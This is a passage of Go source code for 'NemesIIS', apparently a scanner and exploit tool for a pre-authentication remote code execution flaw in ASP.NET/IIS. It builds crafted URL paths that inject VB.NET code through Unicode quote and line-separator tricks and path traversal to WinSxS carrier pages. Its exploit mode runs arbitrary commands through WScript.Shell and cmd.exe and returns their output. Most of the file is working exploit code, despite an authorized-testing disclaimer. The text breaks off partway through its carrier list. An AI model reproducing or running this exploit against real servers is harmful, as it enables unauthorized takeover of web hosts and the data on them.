// NemesIIS is a single-target probe for CVE-2026-142748 (ASP.NET/IIS pre-auth
// RCE via the runtime compilation pipeline).
//
// By default it sends the marker payload only: the injected VB.NET sets a
// random response header to a split nonce and echoes the nonce in the body.
// With -cmd it runs one command through WScript.Shell on the confirmed target.
// It does not read or write files or install anything on the target.
package main

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const (
	userAgent    = "NemesIIS-check/1.0"
	maxBodyBytes = 16 << 20
	disclaimer   = "FOR AUTHORIZED TESTING ONLY!"
)

const asciiBanner = `███╗   ██╗███████╗███╗   ███╗███████╗███████╗██╗██╗███████╗
████╗  ██║██╔════╝████╗ ████║██╔════╝██╔════╝██║██║██╔════╝
██╔██╗ ██║█████╗  ██╔████╔██║█████╗  ███████╗██║██║███████╗
██║╚██╗██║██╔══╝  ██║╚██╔╝██║██╔══╝  ╚════██║██║██║╚════██║
██║ ╚████║███████╗██║ ╚═╝ ██║███████╗███████║██║██║███████║
╚═╝  ╚═══╝╚══════╝╚═╝     ╚═╝╚══════╝╚══════╝╚═╝╚═╝╚══════╝`

func printBanner(useColor bool) {
	fmt.Println()
	fmt.Println(asciiBanner)
	fmt.Println()
	if useColor {
		fmt.Printf("\033[1;31m%s\033[0m\n", disclaimer)
	} else {
		fmt.Println(disclaimer)
	}
	fmt.Println()
}

// ---------------------------------------------------------------------------
// CLI

type multiFlag []string

func (m *multiFlag) String() string { return strings.Join(*m, ",") }

func (m *multiFlag) Set(v string) error {
	*m = append(*m, v)
	return nil
}

// singleTarget accepts exactly one target value; a second -t/-target is an error.
type singleTarget struct {
	value string
	set   bool
}

func (s *singleTarget) String() string { return s.value }

func (s *singleTarget) Set(v string) error {
	if s.set {
		return fmt.Errorf("only one target is allowed")
	}
	s.value = v
	s.set = true
	return nil
}

func usage(w *os.File) {
	fmt.Fprintf(w, `NemesIIS - CVE-2026-142748 ASP.NET/IIS (NemesIIS) pre-authentication RCE check

FOR AUTHORIZED TESTING ONLY!

Usage:
  NemesIIS check   [options] -t TARGET
  NemesIIS exploit [options] -t TARGET -cmd CMD
  NemesIIS [options] -t TARGET

Target (exactly one):
  -t, -target VALUE      host:port, host, URL or [IPv6]:port
  -p, -port N            default port when omitted (default 80)
  -s, -scheme MODE       auto | http | https (default auto)
      -timeout SEC       per-request timeout (default 15)
      -retries N         attempts on network error (default 2)
      -hostname HOST     override canonical Host header
      -base-path PATH    application virtual directory when the target has none (default /; e.g. /owa/auth)
      -no-color          disable ANSI colors
  -o, -output FILE       write the result to FILE as readable text

Probe options:
      -technique NAME    auto | universal | page | page-cookieless (default auto = universal WinSxS carrier)
      -page PATH         existing VB-compiled .aspx page for page/page-cookieless (default /v.aspx)
      -variant NAME      encoding variant: plain, lowerhex, fq, ls2, dots4, case, tok-s, tok-f, tok-a (repeatable)
      -arch NAME         carrier architecture: all | x86 | amd64 | arm64 (default all)
      -winsxs DIR        explicit WinSxS aspnet_webadmin directory name (repeatable)
      -depth N           multi-dot traversal segments before Windows/WinSxS (default 8; raise for deep base paths)
      -back N            override the backslash '..' count in the PathInfo tail (default auto)
      -cmd CMD           run one command after the marker is confirmed (WScript.Shell, short commands)

Target formats:
  192.0.2.10:80
  192.0.2.10
  iis.example.com:443
  https://iis.example.com:443/app
  [2001:db8::1]:80

Examples:
  NemesIIS check -t 192.0.2.10
  NemesIIS check -t https://iis.example.com:443/app -timeout 20
  NemesIIS check -t 192.0.2.10 -variant lowerhex -variant fq -o result.txt
  NemesIIS exploit -t 192.0.2.10 -cmd "whoami /all"
`)
}

func main() {
	os.Exit(run(os.Args[1:]))
}

func run(argv []string) int {
	printBanner(colorEnabled(hasNoColorArg(argv)))
	if len(argv) > 0 && (argv[0] == "check" || argv[0] == "exploit") {
		argv = argv[1:]
	}

	fs := flag.NewFlagSet("NemesIIS", flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	fs.Usage = func() { usage(os.Stderr) }

	var (
		targetFlag   singleTarget
		variantFlags multiFlag
		winsxsFlags  multiFlag
		port         int
		scheme       string
		timeoutSec   int
		retries      int
		hostname     string
		basePath     string
		noColor      bool
		output       string
		technique    string
		page         string
		arch         string
		depth        int
		back         int
		cmd          string
	)

	fs.Var(&targetFlag, "t", "")
	fs.Var(&targetFlag, "target", "")
	fs.IntVar(&port, "p", 80, "")
	fs.IntVar(&port, "port", 80, "")
	fs.StringVar(&scheme, "s", "auto", "")
	fs.StringVar(&scheme, "scheme", "auto", "")
	fs.IntVar(&timeoutSec, "timeout", 15, "")
	fs.IntVar(&retries, "retries", 2, "")
	fs.StringVar(&hostname, "hostname", "", "")
	fs.StringVar(&basePath, "base-path", "/", "")
	fs.BoolVar(&noColor, "no-color", false, "")
	fs.StringVar(&output, "o", "", "")
	fs.StringVar(&output, "output", "", "")
	fs.StringVar(&technique, "technique", "auto", "")
	fs.StringVar(&page, "page", "/v.aspx", "")
	fs.Var(&variantFlags, "variant", "")
	fs.StringVar(&arch, "arch", "all", "")
	fs.Var(&winsxsFlags, "winsxs", "")
	fs.IntVar(&depth, "depth", 8, "")
	fs.IntVar(&back, "back", 0, "")
	fs.StringVar(&cmd, "cmd", "", "")

	if err := fs.Parse(argv); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}
	if fs.NArg() > 0 {
		fmt.Fprintf(os.Stderr, "error: unexpected argument %q (pass the target with -t)\n", fs.Arg(0))
		return 2
	}

	scheme = strings.ToLower(strings.TrimSpace(scheme))
	if scheme == "auto" {
		scheme = ""
	}
	if scheme != "" && scheme != "http" && scheme != "https" {
		fmt.Fprintf(os.Stderr, "error: invalid scheme %q (want auto, http or https)\n", scheme)
		return 2
	}
	technique = strings.ToLower(strings.TrimSpace(technique))
	switch technique {
	case "", "auto":
		technique = "auto"
	case "universal", "page", "page-cookieless":
	default:
		fmt.Fprintf(os.Stderr, "error: invalid technique %q (want auto, universal, page or page-cookieless)\n", technique)
		return 2
	}
	arch = strings.ToLower(strings.TrimSpace(arch))
	switch arch {
	case "", "all", "auto":
		arch = "all"
	case "x86", "amd64", "arm64":
	default:
		fmt.Fprintf(os.Stderr, "error: invalid arch %q (want all, x86, amd64 or arm64)\n", arch)
		return 2
	}
	for _, vn := range variantFlags {
		if _, ok := variants[strings.ToLower(strings.TrimSpace(vn))]; !ok {
			fmt.Fprintf(os.Stderr, "error: invalid variant %q (want plain, lowerhex, fq, ls2, dots4, case, tok-s, tok-f or tok-a)\n", vn)
			return 2
		}
	}
	for _, w := range winsxsFlags {
		if !strings.Contains(w, "aspnet_webadmin") || strings.ContainsAny(w, `/\`) {
			fmt.Fprintf(os.Stderr, "error: -winsxs %q is not a bare WinSxS aspnet_webadmin directory name\n", w)
			return 2
		}
	}
	if port < 1 || port > 65535 {
		fmt.Fprintln(os.Stderr, "error: invalid -port")
		return 2
	}
	if timeoutSec < 1 {
		timeoutSec = 1
	}
	if retries < 0 {
		retries = 0
	}
	if depth < 0 || back < 0 {
		fmt.Fprintln(os.Stderr, "error: invalid -depth/-back")
		return 2
	}
	if !targetFlag.set || strings.TrimSpace(targetFlag.value) == "" {
		fmt.Fprintln(os.Stderr, "error: target required (-t), exactly one target")
		return 2
	}

	opt := Options{
		Timeout:   time.Duration(timeoutSec) * time.Second,
		Retries:   retries,
		Hostname:  strings.TrimSpace(hostname),
		Scheme:    scheme,
		BasePath:  normBasePath(basePath),
		Output:    output,
		Technique: technique,
		Page:      page,
		Variants:  variantFlags,
		Arch:      arch,
		Winsxs:    winsxsFlags,
		Depth:     depth,
		Back:      back,
		Cmd:       cmd,
	}

	target, err := parseTarget(targetFlag.value, targetOptions{
		DefaultPort: port,
		Scheme:      scheme,
		BasePath:    opt.BasePath,
	})
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	pal := newPalette(!colorEnabled(noColor))

	modeLabel := "check mode"
	if opt.Cmd != "" {
		modeLabel = "exploit mode"
	}
	fmt.Printf("%s[*]%s %s  target=%s  timeout=%ds  technique=%s  carriers=%d  variants=%s\n",
		pal.cyan, pal.reset, modeLabel, target.Addr(), timeoutSec, technique, len(selectedCarriers(opt)), strings.Join(variantNames(runnerVariants(opt)), ","))

	runner := NewRunner(ctx, opt)
	var res Result
	if opt.Cmd != "" {
		res = runner.Exploit(target, opt.Cmd)
	} else {
		res = runner.Check(target)
	}
	if err := report(opt, pal, res); err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}
	return 0
}

// ---------------------------------------------------------------------------
// Target parsing (exactly one host per invocation)

type Target struct {
	Host     string
	Port     int
	Scheme   string
	BasePath string
}

// Addr returns host:port in canonical form.
func (t Target) Addr() string {
	return net.JoinHostPort(t.Host, strconv.Itoa(t.Port))
}

type targetOptions struct {
	DefaultPort int
	Scheme      string
	BasePath    string
}

func cleanHost(h string) string {
	h = strings.TrimSpace(h)
	h = strings.TrimPrefix(h, "[")
	h = strings.TrimSuffix(h, "]")
	return h
}

func schemeForPort(port int) string {
	switch port {
	case 443, 8443, 9443, 10443:
		return "https"
	default:
		return "http"
	}
}

func normBasePath(p string) string {
	p = strings.TrimSpace(p)
	if p == "" || p == "/" {
		return "/"
	}
	if !strings.HasPrefix(p, "/") {
		p = "/" + p
	}
	if i := strings.IndexAny(p, "?#"); i >= 0 {
		p = p[:i]
	}
	p = strings.TrimRight(p, "/")
	if p == "" {
		return "/"
	}
	return p
}

// parsePortStr validates a single port number.
func parsePortStr(s string) (int, error) {
	p, err := strconv.Atoi(strings.TrimSpace(s))
	if err != nil || p < 1 || p > 65535 {
		return 0, fmt.Errorf("invalid port %q", s)
	}
	return p, nil
}

// isPrefixTail reports whether a "/..." suffix looks like a CIDR prefix length
// (0-128) or an IPv4 netmask rather than a URL path.
func isPrefixTail(tail string) bool {
	s := tail
	if i := strings.IndexByte(s, ':'); i >= 0 {
		s = s[:i]
	}
	if n, err := strconv.Atoi(s); err == nil && n >= 0 && n <= 128 {
		return true
	}
	ip := net.ParseIP(s)
	return ip != nil && ip.To4() != nil
}

// rejectRange rejects CIDR, wildcard and range expressions so that one
// invocation can never fan out over several addresses.
func rejectRange(rest string) error {
	if strings.Contains(rest, "*") {
		return fmt.Errorf("wildcards and ranges are not supported: %q (pass exactly one host)", rest)
	}
	hostPart := rest
	if i := strings.IndexByte(hostPart, '/'); i >= 0 {
		hostPart = hostPart[:i]
	}
	if i := strings.IndexByte(hostPart, '-'); i > 0 {
		if ip := net.ParseIP(strings.Trim(hostPart[:i], "[]")); ip != nil && ip.To4() != nil {
			return fmt.Errorf("IP ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	if i := strings.IndexByte(rest, '/'); i > 0 {
		if ip := net.ParseIP(strings.Trim(rest[:i], "[]")); ip != nil && isPrefixTail(rest[i+1:]) {
			return fmt.Errorf("CIDR ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	return nil
}

// parseTarget parses exactly one target token. Accepted forms:
//
//	192.0.2.10:80            host:port
//	192.0.2.10               host (default port)
//	iis.example.com:443      hostname:port
//	https://host:443/base    URL (scheme, port, base path)
//	[2001:db8::1]:80         IPv6 literal
func parseTarget(token string, opt targetOptions) (Target, error) {
	token = strings.TrimSpace(token)
	if token == "" {
		return Target{}, fmt.Errorf("empty target")
	}
	// One target per invocation: separators and whitespace mean the caller
	// tried to pass more than one value.
	if strings.ContainsAny(token, " \t\r\n,;") {
		return Target{}, fmt.Errorf("exactly one target is allowed, got %q", token)
	}

	scheme := ""
	explicitScheme := false
	rest := token
	if i := strings.Index(rest, "://"); i > 0 {
		scheme = strings.ToLower(rest[:i])
		if scheme != "http" && scheme != "https" {
			return Target{}, fmt.Errorf("unsupported scheme %q", scheme)
		}
		explicitScheme = true
		rest = rest[i+3:]
	}
	if err := rejectRange(rest); err != nil {
		return Target{}, err
	}

	basePath := opt.BasePath
	if i := strings.Index(rest, "/"); i >= 0 {
		basePath = normBasePath(rest[i:])
		rest = rest[:i]
	}

	host, port, havePort, err := parseHostPort(rest, token)
	if err != nil {
		return Target{}, err
	}
	if !havePort {
		port = opt.DefaultPort
	}
	return Target{
		Host:     host,
		Port:     port,
		Scheme:   pickScheme(port, scheme, explicitScheme, opt),
		BasePath: basePath,
	}, nil
}

// parseHostPort splits host[:port] or [v6][:port] and validates the host.
func parseHostPort(hostPart, token string) (string, int, bool, error) {
	if strings.HasPrefix(hostPart, "[") {
		end := strings.Index(hostPart, "]")
		if end < 0 {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		host := hostPart[1:end]
		if tail := hostPart[end+1:]; strings.HasPrefix(tail, ":") {
			p, err := parsePortStr(tail[1:])
			if err != nil {
				return "", 0, false, err
			}
			return host, p, true, nil
		}
		if tail := hostPart[end+1:]; tail != "" {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		return host, 0, false, nil
	}

	port := 0
	havePort := false
	if idx := strings.LastIndex(hostPart, ":"); idx > 0 && !strings.Contains(hostPart[:idx], ":") {
		p, err := parsePortStr(hostPart[idx+1:])
		if err != nil {
			return "", 0, false, err
		}
		hostPart = hostPart[:idx]
		port, havePort = p, true
	}
	host := cleanHost(hostPart)
	if host == "" {
		return "", 0, false, fmt.Errorf("empty host in %q", token)
	}
	if net.ParseIP(host) == nil {
		for i := 0; i < len(host); i++ {
			c := host[i]
			ok := (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == '_'
			if !ok {
				return "", 0, false, fmt.Errorf("bad host %q in %q", host, token)
			}
		}
	}
	return host, port, havePort, nil
}

func pickScheme(port int, scheme string, explicit bool, opt targetOptions) string {
	if explicit {
		return scheme
	}
	if opt.Scheme != "" && opt.Scheme != "auto" {
		return opt.Scheme
	}
	return schemeForPort(port)
}

// ---------------------------------------------------------------------------
// Payload, encoding variants and request paths

// Unicode characters the VB compiler accepts as string delimiters / line breaks.
// Windows rejects ASCII " and CR/LF in file names but accepts these, which is
// the whole injection primitive: #ExternalSource("<filename>",N) is unescaped.
const (
	rqChar = "\u201D" // right double quotation mark: VB string delimiter
	lqChar = "\u201C" // left double quotation mark: VB string delimiter
	fqChar = "\uFF02" // fullwidth quotation mark: alternative delimiter
	lsChar = "\u2028" // LINE SEPARATOR: VB line break
	psChar = "\u2029" // PARAGRAPH SEPARATOR: alternative line break
)

// Variant is one encoding/path flavour for the same marker payload.
type Variant struct {
	Name     string
	Token    string // cookieless session token (X = reject, S = use, A = auto, F = forms)
	Open     string
	Close    string
	Dots     string
	LowerHex bool
	LowerDir bool // lowercase Windows/WinSxS (Windows is case-insensitive)
}

var variants = map[string]Variant{
	"plain":    {Name: "plain", Token: "/(X(A))/", Open: lqChar, Close: rqChar, Dots: "..."},
	"lowerhex": {Name: "lowerhex", Token: "/(X(A))/", Open: lqChar, Close: rqChar, Dots: "...", LowerHex: true},
	"fq":       {Name: "fq", Token: "/(X(A))/", Open: fqChar, Close: fqChar, Dots: "..."},
	"ls2":      {Name: "ls2", Token: "/(X(A))/", Open: lqChar, Close: rqChar, Dots: "..."},
	"dots4":    {Name: "dots4", Token: "/(X(A))/", Open: lqChar, Close: rqChar, Dots: "...."},
	"case":     {Name: "case", Token: "/(X(A))/", Open: lqChar, Close: rqChar, Dots: "...", LowerDir: true},
	"tok-s":    {Name: "tok-s", Token: "/(S(A))/", Open: lqChar, Close: rqChar, Dots: "..."},
	"tok-f":    {Name: "tok-f", Token: "/(F(A))/", Open: lqChar, Close: rqChar, Dots: "..."},
	"tok-a":    {Name: "tok-a", Token: "/(A(A))/", Open: lqChar, Close: rqChar, Dots: "..."},
}

// PathOpts carries the tunables every technique shares.
type PathOpts struct {
	Depth    int    // number of "..." segments before Windows/WinSxS (8 for a default site)
	Back     int    // number of "\.." segments in the stale-query tail (14)
	Pad      int    // length of the "s" padding segment (42)
	Page     string // existing VB page for page / page-cookieless (e.g. /v.aspx)
	BasePath string // application virtual directory, e.g. /owa/auth
}

func defaultPathOpts() PathOpts {
	// Back 0 means auto: the PathInfo backslash count must equal
	// 1 + depth + number of path components + 1, otherwise Request.Path does
	// not collapse to "/" and the colon/maxUrlLength checks fire.
	return PathOpts{Depth: 8, Back: 0, Pad: 42, Page: "/v.aspx", BasePath: "/"}
}

// randHex returns n random hex characters without modulo bias.
func randHex(n int) string {
	b := make([]byte, (n+1)/2)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)[:n]
}

func randLetters(n int) string {
	const alpha = "abcdefghijklmnopqrstuvwxyz"
	out := make([]byte, n)
	for i := range out {
		v, _ := rand.Int(rand.Reader, big.NewInt(int64(len(alpha))))
		out[i] = alpha[v.Int64()]
	}
	return string(out)
}

// percentEncodePath encodes VB source for the URL path. ASCII path-safe
// characters stay literal (matching the published PoCs); '#', space, quotes,
// line separators and anything non-ASCII become percent-encoded UTF-8.
// '[', ']', '{', '}', '<', '>', '|', '^', '%' are always encoded.
func percentEncodePath(s string, lower bool) string {
	const keep = "-._~!$&'()*+,;=:@"
	var b strings.Builder
	hexDigits := "0123456789ABCDEF"
	if lower {
		hexDigits = "0123456789abcdef"
	}
	writeByte := func(c byte) {
		b.WriteByte('%')
		b.WriteByte(hexDigits[c>>4])
		b.WriteByte(hexDigits[c&0x0F])
	}
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z', c >= '0' && c <= '9':
			b.WriteByte(c)
		case c < 0x80 && strings.IndexByte(keep, c) >= 0:
			b.WriteByte(c)
		default:
			writeByte(c)
		}
	}
	return b.String()
}

// buildVB assembles a complete injected VB.NET fragment. body lines are
// unescaped VB using the variant's quote/separator characters via q().
// The trailing "'" opens a comment that swallows the rest of the file name
// (the traversal to WinSxS); crlf between lines is the variant separator.
func buildVB(v Variant, body []string, seed string) string {
	lines := []string{":”" + ",1)"}
	lines = append(lines, "#If P=0", "End Sub", "Shared Sub New")
	lines = append(lines, body...)
	lines = append(lines, "End Sub", "Sub R(c)", "#Const P=1", "#EndIf")
	// "'<seed>" starts a VB comment: everything the code generator appends
	// after the physical file name (the traversal suffix and the closing quote
	// of #ExternalSource) is swallowed, and the random seed keeps the virtual
	// path unique so ASP.NET compiles a fresh class (and .cctor) per request.
	lines = append(lines, "'"+seed)
	out := strings.Join(lines, "\n")
	// Variant-specific delimiter and line separator. The delimiter in the
	// first line must match the one closing #ExternalSource(...).
	if v.Close != rqChar {
		out = strings.ReplaceAll(out, "”", v.Close)
	}
	if v.Open != lqChar {
		out = strings.ReplaceAll(out, "“", v.Open)
	}
	sep := lsChar
	if v.Name == "ls2" {
		sep = psChar
	}
	out = strings.ReplaceAll(out, "\n", sep)
	return out
}

func q(v Variant, s string) string { return v.Open + s + v.Close }

// vbMarker returns VB that sets a random response header to a split nonce and
// writes the same nonce into the body. The nonce is emitted as two VB string
// literals, so a server that merely echoes the raw URL can never reproduce it.
func vbMarker(v Variant, hdr, nonce string) string {
	a, b := nonce[:len(nonce)/2], nonce[len(nonce)/2:]
	body := []string{
		"Dim r=HttpContext.Current.Response",
		"Dim n=" + q(v, a) + "&" + q(v, b),
		// Nonce first, machine name appended. No WindowsIdentity here: it can
		// throw under partial trust, and keeping the segment short keeps the
		// request comfortably below the URL limits on every carrier.
		"r.Headers(" + q(v, hdr) + ")=n&" + q(v, "|") + "&System.Environment.MachineName",
		"r.Write(n)",
		"r.End",
	}
	return buildVB(v, body, randHex(8))
}

// vbExecWSH runs one command via WScript.Shell.Exec and returns stdout+stderr
// in the same HTTP response. Blocks until the child exits: short commands only.
func vbExecWSH(v Variant, cmdHdr, outHdr, nonce string) string {
	a, b := nonce[:len(nonce)/2], nonce[len(nonce)/2:]
	body := []string{
		"Dim r=HttpContext.Current.Response",
		"Dim c=HttpContext.Current.Request.Headers(" + q(v, cmdHdr) + ")",
		"Dim x=CreateObject(" + q(v, "WScript.Shell") + ").Exec(" + q(v, "cmd.exe /c ") + "&c&" + q(v, " 2>&1") + ")",
		"r.Headers(" + q(v, outHdr) + ")=" + q(v, a) + "&" + q(v, b),
		"r.Write(x.StdOut.ReadAll())",
		"r.End",
	}
	return buildVB(v, body, randHex(8))
}

// cookielessPath wraps an encoded injected segment in a cookieless session
// token and appends the PathInfo tail that normalizes Request.Path back to "/":
//
//	<base>/<token><segment><suffix>/<pad>/..?\..\..?...?x
func cookielessPath(v Variant, segment, suffix string, pathinfoDepth, pad int, basePath string) string {
	base := strings.TrimRight(basePath, "/")
	if pathinfoDepth < 1 {
		pathinfoDepth = 1
	}
	return base + v.Token + segment + suffix + "/" + strings.Repeat("s", pad) + "/..?" + strings.Repeat(`\..`, pathinfoDepth) + "?x"
}

// universalPath builds the one-request WinSxS path.
func universalPath(v Variant, vb string, carrier string, o PathOpts) string {
	dirWindows := "Windows/WinSxS"
	if v.LowerDir {
		dirWindows = "windows/winsxs"
	}
	dots := v.Dots
	suffix := strings.Repeat("/"+dots, o.Depth) + "/" + dirWindows + "/" + carrier + "/default.aspx"
	segment := percentEncodePath(vb, v.LowerHex)
	depth := o.Back
	if depth <= 0 {
		// Windows, WinSxS, carrier, default.aspx = 4 components.
		depth = 1 + o.Depth + 4 + 1
	}
	return cookielessPath(v, segment, suffix, depth, o.Pad, o.BasePath)
}

// pagePath is the simple VulnCheck technique: an existing VB page in the web
// root, preceded by a fake directory that pushes the physical path past the
// 259-char threshold, then "/..%20" to cancel it.
func pagePath(v Variant, vb string, o PathOpts) string {
	page := o.Page
	if !strings.HasPrefix(page, "/") {
		page = "/" + page
	}
	segment := percentEncodePath(vb, v.LowerHex)
	padLen := 250 - len(segment)
	if padLen < 16 {
		padLen = 16
	}
	base := strings.TrimRight(o.BasePath, "/")
	return base + "/" + strings.Repeat("A", padLen) + segment + "/..%20" + page
}

// pageCookielessPath targets an existing VB page while using the cookieless
// stale-query trick, so the payload size is not bounded by maxUrlLength.
func pageCookielessPath(v Variant, vb string, o PathOpts) string {
	page := strings.TrimPrefix(o.Page, "/")
	parts := strings.Split(page, "/")
	suffix := "/" + v.Dots + "/" + strings.Join(parts, "/")
	segment := percentEncodePath(vb, v.LowerHex)
	depth := o.Back
	if depth <= 0 {
		// Fake dir, the "..." segment, page components, the "?".
		depth = 1 + 1 + len(parts) + 1
	}
	return cookielessPath(v, segment, suffix, depth, o.Pad, o.BasePath)
}

// buildRequestPath chooses the technique. technique is one of auto, universal,
// page, page-cookieless. auto uses universal (works on a stock install with no
// site-specific VB page); page* are for engagements where a VB page is known.
func buildRequestPath(technique string, v Variant, vb string, carrier string, o PathOpts) (string, error) {
	switch technique {
	case "", "auto", "universal":
		if carrier == "" {
			return "", fmt.Errorf("universal technique needs a WinSxS carrier")
		}
		return universalPath(v, vb, carrier, o), nil
	case "page":
		return pagePath(v, vb, o), nil
	case "page-cookieless":
		return pageCookielessPath(v, vb, o), nil
	default:
		return "", fmt.Errorf("unknown technique %q (auto, universal, page, page-cookieless)", technique)
	}
}

// ---------------------------------------------------------------------------
// WinSxS carrier directories

// Built-in WinSxS aspnet_webadmin carrier directories (59 entries, x86/amd64/arm64).
// Merged from the public corpus lists (NaiLuo003, Cobrastrike62, owais2003, Iaramsri, 0xSebin,
// YuzuSa1t). Every entry is a directory under C:\Windows\WinSxS holding a DCS-compressed
// default.aspx with no @Page language directive, so ASP.NET compiles it as VB.NET.
// Order: in-box Server 2016/2019/2022/2025 and Windows 11 builds first, older/offline
// packages next, .NET 2.0/3.5 (netfx-) last.
var carriers = []string{
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
	"arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
	"arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	"arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9600.16384_none_1265bfaabed56d74",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9600.16384_none_cab888d3aa59446e",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.33822_none_2144236562d0ad81",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_841a5bd9f80e1060",
